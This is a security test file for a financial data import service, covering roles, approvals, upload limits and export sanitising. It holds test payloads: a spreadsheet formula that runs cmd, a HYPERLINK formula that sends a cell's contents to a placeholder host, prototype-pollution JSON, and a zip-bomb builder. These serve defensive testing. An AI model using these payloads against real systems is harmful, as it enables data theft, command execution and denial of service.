// Security behaviour of the import framework: who may do what, maker-checker, uploads, exports and parsers.
import zlib from 'node:zlib';
import ExcelJS from 'exceljs';
import { beforeAll, describe, expect, it } from 'vitest';
import { insert, query } from '../../db.js';
import { loginAs, makeAccount, makeBank, resetDb, seedBasics } from '../../../test/helpers.js';
import { FILE_LIMITS, inspectXlsxContainer, readCsv, readFile } from './files.js';
import { ParseError, matchHeaders, normalizeHeader, parseBoolean, parseChoice, parseDate, parseNumber } from './parse.js';
import { csvOf, rowsOf, sendFile, uploadBatch, removeBatch, loadApproved } from './testkit.js';

const db = { query };
let base; let ops; let checker; let viewer; let both; let acct; let sec;

beforeAll(async () => {
  await resetDb();
  base = await seedBasics();
  acct = base.account.code;
  sec = base.equity.code;
  ops = await loginAs('operations');
  checker = await loginAs('checker');
  viewer = await loginAs('viewer');
  both = await loginAs('operations', 'checker');
});

const priceFile = (rows, head = ['Security', 'Date', 'Close']) => csvOf([head, ...rows]);
const cashFile = (rows) => csvOf([['Account', 'Date', 'Amount'], ...rows]);
const auditActions = async (entity, id) => (await query('select action, user_id from audit_log where entity = $1 and entity_id = $2 order by id', [entity, id])).rows;

/** A zip archive built by hand: entries are { name, data, declared? } (declared = the size the headers claim). */
function makeZip(entries) {
  const locals = [];
  const central = [];
  let offset = 0;
  for (const e of entries) {
    const name = Buffer.from(e.name);
    const body = zlib.deflateRawSync(e.data);
    const size = e.declared ?? e.data.length;
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt16LE(8, 8);
    local.writeUInt32LE(body.length, 18);
    local.writeUInt32LE(size, 22);
    local.writeUInt16LE(name.length, 26);
    const dir = Buffer.alloc(46);
    dir.writeUInt32LE(0x02014b50, 0);
    dir.writeUInt16LE(20, 4);
    dir.writeUInt16LE(20, 6);
    dir.writeUInt16LE(8, 10);
    dir.writeUInt32LE(body.length, 20);
    dir.writeUInt32LE(size, 24);
    dir.writeUInt16LE(name.length, 28);
    dir.writeUInt32LE(offset, 42);
    locals.push(local, name, body);
    central.push(dir, name);
    offset += 30 + name.length + body.length;
  }
  const dirBytes = Buffer.concat(central);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(entries.length, 8);
  end.writeUInt16LE(entries.length, 10);
  end.writeUInt32LE(dirBytes.length, 12);
  end.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, dirBytes, end]);
}

describe('roles', () => {
  it('a viewer changes nothing, an operations user decides nothing and a checker loads nothing', async () => {
    const up = await uploadBatch(ops, 'opening_cash', cashFile([[acct, '2024-07-01', '10']]), { fileName: 'roles.csv' });
    expect(up.status).toBe(201);
    const id = up.body.id;
    const [row] = await rowsOf(ops, id);
    const file = priceFile([[sec, '2025-02-01', '10']]);
    for (const client of [viewer, checker]) {
      expect((await uploadBatch(client, 'prices', file)).status).toBe(403);
      expect((await sendFile(client, '/api/imports/inspect', { template: 'prices', content: file })).status).toBe(403);
      expect((await client.post('/api/imports/mappings', { template_code: 'prices', name: 'M', mapping: {} })).status).toBe(403);
      expect((await client.put('/api/imports/mappings/1', { name: 'M' })).status).toBe(403);
      expect((await client.delete('/api/imports/mappings/1')).status).toBe(403);
      expect((await client.put(`/api/imports/rows/${row.id}`, { values: { amount: '11' } })).status).toBe(403);
      for (const step of ['validate', 'submit', 'post', 'delete']) expect((await client.post(`/api/imports/batches/${id}/${step}`)).status).toBe(403);
    }
    for (const step of ['approve', 'reject']) {
      expect((await viewer.post(`/api/imports/batches/${id}/${step}`, { reason: 'x' })).status).toBe(403);
      expect((await ops.post(`/api/imports/batches/${id}/${step}`, { reason: 'x' })).status).toBe(403);
    }
    expect((await query('select status from import_batch where id = $1', [id])).rows[0].status).toBe('validated');
    await removeBatch(ops, checker, id);
  });

  it('the import batch register report is not for every role', async () => {
    expect((await viewer.post('/api/reports/import-batch-register/run', {})).status).toBe(403);
    expect((await ops.post('/api/reports/import-batch-register/run', {})).status).toBe(200);
  });
});

describe('per-client isolation', () => {
  it('a user limited to some clients cannot read or use the import workflow at all', async () => {
    const up = await uploadBatch(ops, 'opening_cash', cashFile([[acct, '2024-07-02', '10']]), { fileName: 'inside.csv' });
    const id = up.body.id;
    const [row] = await rowsOf(ops, id);
    const scoped = await loginAs('operations', 'checker');
    await insert(db, 'user_scope', { user_id: scoped.user.id, scope_kind: 'account', scope_id: base.account.id });

    // Even a batch whose only row is an account they cover: the file, its history and its messages are firm-wide.
    for (const url of ['/api/imports/batches', `/api/imports/batches/${id}`, `/api/imports/batches/${id}/rows`, `/api/imports/batches/${id}/errors.csv`, '/api/imports/mappings']) {
      expect((await scoped.get(url)).status, url).toBe(403);
    }
    const file = cashFile([[acct, '2024-07-03', '10']]);
    expect((await uploadBatch(scoped, 'opening_cash', file)).status).toBe(403);
    expect((await sendFile(scoped, '/api/imports/inspect', { template: 'opening_cash', content: file })).status).toBe(403);
    expect((await scoped.put(`/api/imports/rows/${row.id}`, { values: { amount: '11' } })).status).toBe(403);
    expect((await scoped.post('/api/imports/mappings', { template_code: 'prices', name: 'S', mapping: {} })).status).toBe(403);
    for (const step of ['validate', 'submit', 'approve', 'reject', 'post', 'delete']) {
      expect((await scoped.post(`/api/imports/batches/${id}/${step}`, { reason: 'x' })).status, step).toBe(403);
    }
    expect((await query('select status from import_batch where id = $1', [id])).rows[0].status).toBe('validated');
    // Reference data stays readable.
    expect((await scoped.get('/api/imports/templates')).status).toBe(200);
    await removeBatch(ops, checker, id);
  });

  it('a row id only works together with its own batch, and unknown ids are 404', async () => {
    expect((await ops.put('/api/imports/rows/987654321', { values: { amount: '1' } })).status).toBe(404);
    expect((await ops.get('/api/imports/batches/987654321/rows')).status).toBe(404);
    expect((await ops.get('/api/imports/batches/987654321/errors.csv')).status).toBe(404);
    expect((await checker.post('/api/imports/batches/987654321/approve')).status).toBe(404);
  });
});

describe('maker-checker', () => {
  it('nobody approves or rejects a batch they uploaded, even holding both roles', async () => {
    const up = await uploadBatch(both, 'opening_cash', cashFile([[acct, '2024-07-04', '10']]), { fileName: 'own.csv' });
    const id = up.body.id;
    expect((await both.post(`/api/imports/batches/${id}/submit`)).status).toBe(200);
    const mine = await both.post(`/api/imports/batches/${id}/approve`);
    expect(mine.status).toBe(403);
    expect(mine.body.error.message).toMatch(/You uploaded this batch/);
    expect((await both.post(`/api/imports/batches/${id}/reject`, { reason: 'mine' })).status).toBe(403);
    // Posting is refused until somebody else has approved it.
    expect((await both.post(`/api/imports/batches/${id}/post`)).status).toBe(422);
    expect((await checker.post(`/api/imports/batches/${id}/approve`)).status).toBe(200);
    // A decision is taken once: the batch is no longer waiting.
    expect((await checker.post(`/api/imports/batches/${id}/approve`)).status).toBe(422);
    await removeBatch(both, checker, id);
  });

  it('whoever corrects a row of somebody else\'s batch cannot approve it afterwards', async () => {
    const up = await uploadBatch(ops, 'opening_cash', cashFile([[acct, '2024-07-05', '10'], [acct, '2024-07-06', 'ten']]), { fileName: 'edited.csv' });
    const id = up.body.id;
    const [bad] = await rowsOf(ops, id, 'error');
    // The second user changes the amount that will be posted, then tries to wave their own change through.
    const fix = await both.put(`/api/imports/rows/${bad.id}`, { values: { amount: '999999' } });
    expect(fix.status).toBe(200);
    expect((await both.post(`/api/imports/batches/${id}/submit`)).status).toBe(200);
    const res = await both.post(`/api/imports/batches/${id}/approve`);
    expect(res.status).toBe(403);
    expect(res.body.error.message).toMatch(/You corrected rows of this batch/);
    expect((await query('select status, approved_by from import_batch where id = $1', [id])).rows[0]).toEqual({ status: 'pending_approval', approved_by: null });
    // The uploader cannot either; an uninvolved checker can.
    const opsChecker = await loginAs('checker');
    await query('update app_user set roles = $2 where id = $1', [ops.user.id, ['operations', 'checker']]);
    try {
      expect((await ops.post(`/api/imports/batches/${id}/approve`)).status).toBe(403);
    } finally {
      await query('update app_user set roles = $2 where id = $1', [ops.user.id, ['operations']]);
    }
    expect((await opsChecker.post(`/api/imports/batches/${id}/approve`)).status).toBe(200);
    await removeBatch(ops, checker, id);
  });
});

describe('second approver', () => {
  it('a posted batch is deleted only when a second person approves; an unposted one is discarded at once', async () => {
    const draft = await uploadBatch(ops, 'prices', priceFile([[sec, '2025-06-02', '51']]), { fileName: 'second-draft.csv' });
    expect((await ops.post(`/api/imports/batches/${draft.body.id}/delete`)).body).toMatchObject({ status: 'deleted', undone: 0 });

    const { id, status } = await loadApproved(ops, checker, 'prices', priceFile([[sec, '2025-06-03', '52']]), { fileName: 'second-posted.csv' });
    expect(status).toBe('posted');
    const price = async () => (await query("select count(*)::int as n from price where security_id = $1 and date = '2025-06-03'", [base.equity.id])).rows[0].n;
    expect((await ops.post(`/api/imports/batches/${id}/delete`)).status).toBe(400); // a reason is needed
    const asked = await ops.post(`/api/imports/batches/${id}/delete`, { reason: 'Wrong price file for the day' });
    expect(asked.status).toBe(202);
    expect(asked.body).toMatchObject({ id, status: 'posted', pending_approval: true, action_request: { kind: 'import_batch_delete', target_id: id, status: 'pending', summary: 'Undo the 1 row this batch posted' } });
    expect(await price()).toBe(1);
    expect((await ops.post(`/api/imports/batches/${id}/delete`, { reason: 'Again' })).status).toBe(409);
    const request = asked.body.action_request;
    expect((await ops.post(`/api/action-requests/${request.id}/approve`)).status).toBe(403);
    // `both` loads and checks, and did not ask: they may approve.
    const done = await both.post(`/api/action-requests/${request.id}/approve`);
    expect(done.status).toBe(200);
    expect(done.body.result).toMatchObject({ id, status: 'deleted', undone: 1, deleted_by: both.user.id });
    expect(await price()).toBe(0);
    expect(await auditActions('action_request', request.id)).toEqual([{ action: 'request', user_id: ops.user.id }, { action: 'approve', user_id: both.user.id }]);
    expect((await auditActions('import_batch', id)).at(-1)).toEqual({ action: 'delete', user_id: both.user.id });
  });

  it('a user limited to some clients never sees or decides a request about a batch', async () => {
    const up = { body: await loadApproved(ops, checker, 'prices', priceFile([[sec, '2025-06-04', '53']]), { fileName: 'second-scoped.csv' }) };
    const request = (await ops.post(`/api/imports/batches/${up.body.id}/delete`, { reason: 'Duplicate of the vendor feed' })).body.action_request;
    const scoped = await loginAs('operations', 'checker');
    await query("insert into user_scope (user_id, scope_kind, scope_id) values ($1, 'account', $2)", [scoped.user.id, base.account.id]);
    expect((await scoped.get('/api/action-requests')).body.rows).toEqual([]);
    expect((await scoped.get(`/api/action-requests/${request.id}`)).status).toBe(404);
    expect((await scoped.post(`/api/action-requests/${request.id}/approve`)).status).toBe(404);
    expect((await removeBatch(ops, checker, up.body.id)).status).toBe(409); // already waiting
    expect((await checker.post(`/api/action-requests/${request.id}/approve`)).status).toBe(200);
  });
});

describe('mass assignment and audit', () => {
  it('a row correction takes template fields only, and every change is on the audit trail with its user', async () => {
    const up = await uploadBatch(ops, 'opening_cash', cashFile([[acct, '2024-07-07', 'x']]), { fileName: 'audit.csv' });
    const id = up.body.id;
    const [row] = await rowsOf(ops, id);
    for (const key of ['status', 'batch_id', 'created_ref', 'account_id', '__proto__', 'constructor']) {
      const res = await ops.put(`/api/imports/rows/${row.id}`, JSON.parse(`{"status":"posted","batch_id":1,"values":{"${key}":"posted"}}`));
      expect(res.status, key).toBe(400);
    }
    expect((await ops.put(`/api/imports/rows/${row.id}`, { values: { amount: { $gt: 0 } } })).status).toBe(400);
    expect((await ops.put(`/api/imports/rows/${row.id}`, { values: { amount: 'x'.repeat(5000) } })).status).toBe(400);
    const ok = await ops.put(`/api/imports/rows/${row.id}`, { status: 'posted', batch_id: 1, created_ref: { entity: 'txn', id: 1 }, values: { amount: '25' } });
    expect(ok.body.row).toMatchObject({ status: 'valid', batch_id: id, created_ref: null });
    expect((await ops.post(`/api/imports/batches/${id}/validate`)).status).toBe(200);
    expect(await auditActions('import_batch', id)).toEqual([
      { action: 'upload', user_id: ops.user.id }, { action: 'update_row', user_id: ops.user.id }, { action: 'revalidate', user_id: ops.user.id },
    ]);
    const change = (await query("select before, after from audit_log where entity = 'import_batch' and entity_id = $1 and action = 'update_row'", [id])).rows[0];
    expect(change).toEqual({ before: { row_no: 2, amount: 'x' }, after: { row_no: 2, amount: '25' } });
    await removeBatch(ops, checker, id);
  });

  it('a saved mapping takes its three fields only and is audited', async () => {
    const res = await ops.post('/api/imports/mappings', { template_code: 'prices', name: 'Vendor', mapping: { Px: 'close' }, id: 999, created_by: 1, system: true });
    expect(res.status).toBe(201);
    expect(res.body).toMatchObject({ name: 'Vendor', created_by: ops.user.id, mapping: { Px: 'close' } });
    expect(res.body.id).not.toBe(999);
    expect((await ops.post('/api/imports/mappings', { template_code: 'prices', name: 'Bad', mapping: { Px: { toString: 'close' } } })).status).toBe(400);
    expect((await ops.post('/api/imports/mappings', JSON.parse('{"template_code":"prices","name":"Bad","mapping":{"__proto__":"close"}}'))).status).toBe(400);
    expect((await ops.post('/api/imports/mappings', { template_code: 'prices', name: 'x'.repeat(300), mapping: {} })).status).toBe(400);
    expect((await ops.put(`/api/imports/mappings/${res.body.id}`, { name: 'Vendor 2', template_code: 'transactions' })).body).toMatchObject({ name: 'Vendor 2', template_code: 'prices' });
    expect((await ops.delete(`/api/imports/mappings/${res.body.id}`)).status).toBe(204);
    expect(await auditActions('import_mapping', res.body.id)).toEqual(['save', 'update', 'delete'].map((action) => ({ action, user_id: ops.user.id })));
  });
});

describe('uploads', () => {
  it('goes by what a file contains, not by what it is called', async () => {
    const send = (content, fileName) => uploadBatch(ops, 'prices', content, { fileName });
    expect((await send(Buffer.from('%PDF-1.7\n1 0 obj\n'), 'prices.csv')).status).toBe(400);
    expect((await send(Buffer.concat([Buffer.from('89504e470d0a1a0a', 'hex'), Buffer.alloc(64)]), 'prices.csv')).status).toBe(400);
    expect((await send(Buffer.concat([Buffer.from('MZ'), Buffer.alloc(200)]), 'prices.csv')).status).toBe(400);
    expect((await send(Buffer.concat([Buffer.from('d0cf11e0a1b11ae1', 'hex'), Buffer.alloc(64)]), 'prices.xlsx')).status).toBe(400);
    const fake = await send(priceFile([[sec, '2025-02-02', '10']]), 'prices.xlsx');
    expect(fake.status).toBe(400);
    expect(fake.body.error.message).toMatch(/could not be read as an Excel workbook/);
    expect((await query("select count(*)::int as n from import_batch where file_name like 'prices.%'")).rows[0].n).toBe(0);
  });

  it('refuses a file over 10 MB, extra files, extra fields and oversized fields', async () => {
    const big = await uploadBatch(ops, 'prices', Buffer.alloc(10 * 1024 * 1024 + 10, 'a'), { fileName: 'big.csv' });
    expect(big.status).toBe(413);
    const file = priceFile([[sec, '2025-02-03', '10']]);
    const start = () => ops.raw().post('/api/imports/batches').set('Authorization', `Bearer ${ops.token}`).field('template_code', 'prices');
    expect((await start().attach('file', Buffer.from(file), 'a.csv').attach('file', Buffer.from(file), 'b.csv')).status).toBe(400);
    expect((await start().attach('other', Buffer.from(file), 'a.csv')).status).toBe(400);
    let many = start();
    for (let i = 0; i < 20; i++) many = many.field(`extra${i}`, 'x');
    expect((await many.attach('file', Buffer.from(file), 'a.csv')).status).toBe(400);
    expect((await start().field('mapping', JSON.stringify({ a: 'x'.repeat(70 * 1024) })).attach('file', Buffer.from(file), 'a.csv')).status).toBe(400);
    expect((await start().field('mapping', '{}').field('mapping', '{}').attach('file', Buffer.from(file), 'a.csv')).status).toBe(400);
    expect((await query("select count(*)::int as n from import_batch where file_name in ('a.csv', 'b.csv', 'big.csv')")).rows[0].n).toBe(0);
  });

  it('parses the mapping and options fields safely and keeps only the options it knows', async () => {
    const file = priceFile([[sec, '2025-02-04', '10']], ['Instrument', 'Dt', 'Px']);
    const send = (extra) => sendFile(ops, '/api/imports/batches', { template: 'prices', content: file, fileName: 'fields.csv', ...extra });
    const raw = (field, text) => ops.raw().post('/api/imports/batches').set('Authorization', `Bearer ${ops.token}`).field('template_code', 'prices').field(field, text).attach('file', Buffer.from(file), 'fields.csv');
    expect((await raw('mapping', '{"__proto__":{"polluted":"yes"},"Px":"close"}')).status).toBe(400);
    expect((await raw('mapping', '{"constructor":{"prototype":{"polluted":"yes"}}}')).status).toBe(400);
    expect((await raw('options', '{"__proto__":{"force":true}}')).status).toBe(400);
    expect((await raw('mapping', '[1,2]')).status).toBe(400);
    expect((await raw('mapping', '{"Px":{"key":"close"}}')).status).toBe(400);
    expect((await raw('options', '{"delimiter":"x"}')).status).toBe(400);
    expect({}.polluted).toBeUndefined();
    expect({}.force).toBeUndefined();
    const ok = await send({ mapping: { Instrument: 'security', Dt: 'date', Px: 'close' }, options: { dry_run: false, requires_approval: true, status: 'posted', anything: 'else', sheet: 'x' } });
    expect(ok.status).toBe(201);
    // prices never need approval: the uploader cannot switch a stored option by sending it.
    expect(ok.body.options).toEqual({ dry_run: false, sheet: 'x', requires_approval: false });
    expect(ok.body.status).toBe('validated');
    await removeBatch(ops, checker, ok.body.id);
  });

  it('stores a tidy file name and survives headings named like object internals', async () => {
    const file = csvOf([['Security', 'Date', 'Close', 'constructor', '__proto__', 'toString'], [sec, '2025-02-05', '10', 'a', 'b', 'c'], ['NOPE', '2025-02-05', '10', 'a', 'b', 'c']]);
    const up = await uploadBatch(ops, 'prices', file, { fileName: 'q1 "prices" <b>&;.csv' });
    expect(up.status).toBe(201);
    expect(up.body.file_name).toMatch(/^[\w.\- ()]+$/);
    expect(up.body.file_name).toMatch(/\.csv$/);
    expect(up.body.headers).toEqual(['Security', 'Date', 'Close', 'constructor (column)', '__proto__ (column)', 'toString (column)']);
    const rows = await rowsOf(ops, up.body.id);
    expect(rows[0].raw).toMatchObject({ 'constructor (column)': 'a', '__proto__ (column)': 'b', 'toString (column)': 'c' });
    const csv = await ops.get(`/api/imports/batches/${up.body.id}/errors.csv`);
    expect(csv.text.split('\n')[1]).toBe('NOPE,2025-02-05,10,a,b,c,"Security code or ISIN: Unknown security ""NOPE"""');
    await removeBatch(ops, checker, up.body.id);
  });

  it('caps rows, columns and cell length of a CSV', async () => {
    expect(() => readCsv(`a\n${'x\n'.repeat(FILE_LIMITS.rows + 1)}`)).toThrow(/more than 50,000 rows/);
    expect(readCsv(`a\n${'x\n'.repeat(FILE_LIMITS.rows)}`).rows).toHaveLength(FILE_LIMITS.rows);
    expect(() => readCsv(`${Array.from({ length: FILE_LIMITS.columns + 1 }, (_, i) => `c${i}`).join(',')}\n1`)).toThrow(/more than 200 columns/);
    expect(() => readCsv(`a,b\n${','.repeat(5 * 1024 * 1024)}`)).toThrow(/more than 200 columns/);
    expect(() => readCsv(`a\n${'x'.repeat(FILE_LIMITS.cellLength + 1)}`)).toThrow(/Row 2 has a cell longer than 2,000 characters/);
    expect(() => readCsv(`a\n"${'x'.repeat(1024 * 1024)}`)).toThrow(/too long to be read|could not be read as CSV/);
    const long = await uploadBatch(ops, 'prices', priceFile([[sec, '2025-02-06', '1'.repeat(50000)]]), { fileName: 'long.csv' });
    expect(long.status).toBe(400);
    expect(JSON.stringify(long.body).length).toBeLessThan(1000);
  });

  it('refuses a workbook that is a zip bomb, whatever its headers claim, without unpacking it', async () => {
    const sheet = Buffer.alloc(FILE_LIMITS.xlsxInflatedBytes + 1024 * 1024, 0x20);
    for (const declared of [undefined, 100]) {
      const bomb = makeZip([{ name: '[Content_Types].xml', data: Buffer.from('<Types/>') }, { name: 'xl/worksheets/sheet1.xml', data: sheet, declared }]);
      expect(bomb.length).toBeLessThan(1024 * 1024);
      const started = Date.now();
      expect(() => inspectXlsxContainer(bomb)).toThrow(/larger than 100 MB once opened/);
      await expect(readFile(bomb, 'bomb.xlsx')).rejects.toMatchObject({ status: 400 });
      expect(Date.now() - started).toBeLessThan(5000);
    }
    const res = await uploadBatch(ops, 'prices', makeZip([{ name: 'xl/worksheets/sheet1.xml', data: sheet }]), { fileName: 'bomb.xlsx' });
    expect(res.status).toBe(400);
    expect(res.body.error.message).toMatch(/larger than 100 MB once opened/);
  }, 60000);

  it('refuses a workbook with a huge sheet, too many parts, or a damaged or unsupported container', async () => {
    const rows = Buffer.from(`<worksheet><sheetData>${'<row r="1"><c r="A1"><v>1</v></c></row>'.repeat(FILE_LIMITS.rows + 1001)}</sheetData></worksheet>`);
    expect(() => inspectXlsxContainer(makeZip([{ name: 'xl/worksheets/sheet1.xml', data: rows }]))).toThrow(/more than 50,000 rows/);
    const parts = Array.from({ length: FILE_LIMITS.xlsxEntries + 1 }, (_, i) => ({ name: `p${i}`, data: Buffer.from('x') }));
    expect(() => inspectXlsxContainer(makeZip(parts))).toThrow(/too many parts/);
    const good = makeZip([{ name: 'a.xml', data: Buffer.from('<a/>') }]);
    expect(inspectXlsxContainer(good)).toEqual({ entries: 1, inflatedBytes: 4 });
    expect(() => inspectXlsxContainer(good.subarray(0, good.length - 30))).toThrow(/could not be read as an Excel workbook/);
    const encrypted = Buffer.from(good);
    encrypted.writeUInt16LE(1, encrypted.indexOf(Buffer.from('504b0102', 'hex')) + 8);
    expect(() => inspectXlsxContainer(encrypted)).toThrow(/could not be read as an Excel workbook/);
    expect(() => inspectXlsxContainer(Buffer.from('a,b\n1,2\n'))).toThrow(/could not be read as an Excel workbook/);
    // A real workbook passes the same check.
    const wb = new ExcelJS.Workbook();
    wb.addWorksheet('px').addRows([['Security', 'Date', 'Close'], [sec, '2025-02-07', 10]]);
    const real = Buffer.from(await wb.xlsx.writeBuffer());
    expect(inspectXlsxContainer(real).entries).toBeGreaterThan(3);
    expect((await readFile(real, 'real.xlsx')).rows).toHaveLength(1);
  });
});

describe('exports', () => {
  it('errors.csv neutralises formulas typed into the uploaded file and is always a download', async () => {
    const file = csvOf([
      ['Security', 'Date', 'Close', '=cmd|\'/c calc\'!A1'],
      ['=HYPERLINK("http://example.invalid/?"&A1,"open")', '2025-02-08', '-12.50', '@SUM(1+1)'],
      ['+1+1', '2025-02-08', '-7', '-2+3'],
      ['\tTAB', '2025-02-08', '1e3', 'plain'],
    ]);
    const up = await uploadBatch(ops, 'prices', file, { fileName: 'formula.csv' });
    expect(up.body).toMatchObject({ error_rows: 3 });
    const res = await ops.get(`/api/imports/batches/${up.body.id}/errors.csv`);
    expect(res.status).toBe(200);
    expect(res.headers['content-disposition']).toBe(`attachment; filename="import-${up.body.id}-errors.csv"`);
    expect(res.headers['x-content-type-options']).toBe('nosniff');
    expect(res.headers['content-type']).toMatch(/^text\/csv/);
    const { parse } = await import('csv-parse/sync');
    const cells = parse(res.text, { relax_column_count: true });
    expect(cells[0][3]).toBe('\'=cmd|\'/c calc\'!A1');
    expect(cells[1][0]).toBe('\'=HYPERLINK("http://example.invalid/?"&A1,"open")');
    expect(cells[1][2]).toBe('-12.50'); // a negative number stays a number
    expect(cells[1][3]).toBe('\'@SUM(1+1)');
    expect(cells[2][0]).toBe('\'+1+1');
    expect(cells[2][2]).toBe('-7');
    expect(cells[2][3]).toBe('\'-2+3');
    for (const row of cells) for (const cell of row) expect(/^[=+@\t\r]/.test(cell), cell).toBe(false);
    for (const row of cells) for (const cell of row) expect(/^-/.test(cell) && !/^-\d+(\.\d+)?$/.test(cell), cell).toBe(false);
    const sample = await viewer.get('/api/imports/templates/prices/sample.csv');
    expect(sample.headers['content-disposition']).toBe('attachment; filename="prices-sample.csv"');
    expect(sample.headers['x-content-type-options']).toBe('nosniff');
    await removeBatch(ops, checker, up.body.id);
  });

  it('shows bank account numbers in full only to the people who load and approve batches', async () => {
    const bank = await makeBank();
    const account = await makeAccount({ name: 'Bank holder' });
    const file = csvOf([['Account code', 'Bank code', 'Bank account number'], [account.code, bank.code, '000123456789'], [account.code, 'NOBANK', '000987654321']]);
    const up = await uploadBatch(ops, 'account_banks', file, { fileName: 'banks.csv' });
    expect(up.status).toBe(201);
    const full = await rowsOf(ops, up.body.id);
    expect(full.map((r) => r.raw['Bank account number'])).toEqual(['000123456789', '000987654321']);
    expect((await rowsOf(checker, up.body.id))[0].parsed.account_no).toBe('000123456789');
    const masked = await rowsOf(viewer, up.body.id);
    expect(masked.map((r) => r.raw['Bank account number'])).toEqual(['••••••••6789', '••••••••4321']);
    expect(masked[0].parsed.account_no).toBe('••••••••6789');
    const csv = await viewer.get(`/api/imports/batches/${up.body.id}/errors.csv`);
    expect(csv.text).not.toContain('000987654321');
    expect(csv.text).toContain('••••••••4321');
    expect((await ops.get(`/api/imports/batches/${up.body.id}/errors.csv`)).text).toContain('000987654321');
    await removeBatch(ops, checker, up.body.id);
  });

  it('treats % and _ in the file name search as text', async () => {
    const up = await uploadBatch(ops, 'prices', priceFile([[sec, '2025-02-09', '10']]), { fileName: 'plain-name.csv' });
    expect((await ops.get('/api/imports/batches', { q: '%' })).body.rows).toEqual([]);
    expect((await ops.get('/api/imports/batches', { q: 'plain_name' })).body.rows).toEqual([]);
    expect((await ops.get('/api/imports/batches', { q: 'plain-name' })).body.rows.map((b) => b.id)).toEqual([up.body.id]);
    expect((await ops.get('/api/imports/batches?q=a&q=b&status=validated&status=posted')).status).toBe(200);
    await removeBatch(ops, checker, up.body.id);
  });
});

describe('parsers', () => {
  const timed = (fn) => {
    const started = process.hrtime.bigint();
    try {
      fn();
    } catch (err) {
      if (!(err instanceof ParseError)) throw err;
    }
    return Number(process.hrtime.bigint() - started) / 1e6;
  };

  it('a pathological 50,000-character cell is answered in well under a second by every parser', () => {
    const n = 50000;
    const cells = [
      '1'.repeat(n), `${'1,'.repeat(n / 2)}x`, `${'12,'.repeat(n / 3)}`, `(${'9'.repeat(n)}`, `${' '.repeat(n)}1x`, `${'1'.repeat(n)}e${'9'.repeat(20)}`,
      `${'0'.repeat(n)}-`, `${'1-'.repeat(n / 2)}`, `1-${'a'.repeat(n)}-2025`, `01 ${'Jan '.repeat(n / 4)}`, `2025-01-01T${'00:'.repeat(n / 3)}`, `${'.'.repeat(n)}`,
      `${'dr'.repeat(n / 2)}`, `${'%'.repeat(n)}`, `${'₹'.repeat(n)}`, `${'-'.repeat(n)}`, `${'y'.repeat(n)}`, `${'A b_c-'.repeat(n / 6)}`,
    ];
    const columns = [{ key: 'close', label: 'Close', aliases: ['px'] }];
    for (const cell of cells) {
      const ms = Math.max(
        timed(() => parseNumber(cell)), timed(() => parseDate(cell)), timed(() => parseBoolean(cell)), timed(() => parseChoice(cell, ['buy', 'sell'])),
        timed(() => normalizeHeader(cell)), timed(() => matchHeaders([cell], columns, { [cell]: 'close' })),
      );
      expect(ms, cell.slice(0, 20)).toBeLessThan(200);
    }
  });

  it('refuses over-long dates and numbers, and exponents that would expand to millions of digits', () => {
    expect(() => parseNumber('1e999999999')).toThrow(ParseError);
    expect(() => parseNumber('1e-999999999')).toThrow(ParseError);
    expect(() => parseNumber('9'.repeat(61))).toThrow(ParseError);
    expect(() => parseDate(`2025-01-01${' '.repeat(40)}x`)).toThrow(ParseError);
    expect(parseNumber('1.5e3')).toBe('1500');
    expect(parseNumber('12,34,567.50')).toBe('1234567.5');
    expect(parseNumber('(1,500.00)')).toBe('-1500');
    expect(parseDate('31-Mar-2025')).toBe('2025-03-31');
    // The message repeats only the start of what was sent.
    let message = '';
    try {
      parseNumber('x'.repeat(50000));
    } catch (err) {
      message = err.message;
    }
    expect(message.length).toBeLessThan(100);
  });

  it('does not treat inherited object properties as mapped headings', () => {
    const out = matchHeaders(['constructor', 'toString', 'Close'], [{ key: 'close', label: 'Close' }], { constructor: 'close' });
    expect(out.mapping).toEqual({ constructor: 'close' });
    expect(out.unmapped_headers).toEqual(['toString', 'Close']);
    expect(matchHeaders(['Px'], [{ key: 'close', label: 'Close' }], { Px: { key: 'close' } }).mapping).toEqual({});
  });
});
